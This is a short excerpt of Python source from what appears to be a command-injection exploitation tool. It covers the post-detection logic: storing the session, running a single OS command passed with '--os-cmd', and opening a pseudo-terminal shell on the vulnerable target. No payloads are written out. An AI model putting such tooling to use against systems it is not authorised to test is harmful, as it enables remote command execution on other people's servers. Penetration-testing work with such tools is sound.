      _register_post_detection_action(lambda: registry_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique))
      if menu.options.os_cmd:
        # Run the command given with '--os-cmd', once, whichever technique got there first.
        def _run_os_cmd(separator=separator, maxlen=maxlen, TAG=TAG, cmd=menu.options.os_cmd, prefix=prefix, suffix=suffix, whitespace=whitespace, timesec=timesec, http_request_method=http_request_method, url=url, vuln_parameter=vuln_parameter, OUTPUT_TEXTFILE=OUTPUT_TEXTFILE, interpreter=interpreter, filename=filename, url_time_response=url_time_response, technique=technique):
          if settings.OS_CMD_DONE:
            return
          settings.OS_CMD_DONE = True
          enumeration.single_os_cmd_exec(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)
        _register_post_detection_action(_run_os_cmd)
      # Pseudo-Terminal shell
      if pseudo_terminal_shell(injector, separator, maxlen, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique, no_result, timesec, payload, OUTPUT_TEXTFILE, url_time_response) == None:
        continue
      else:
        return

  return exit_handler(no_result)

# eof
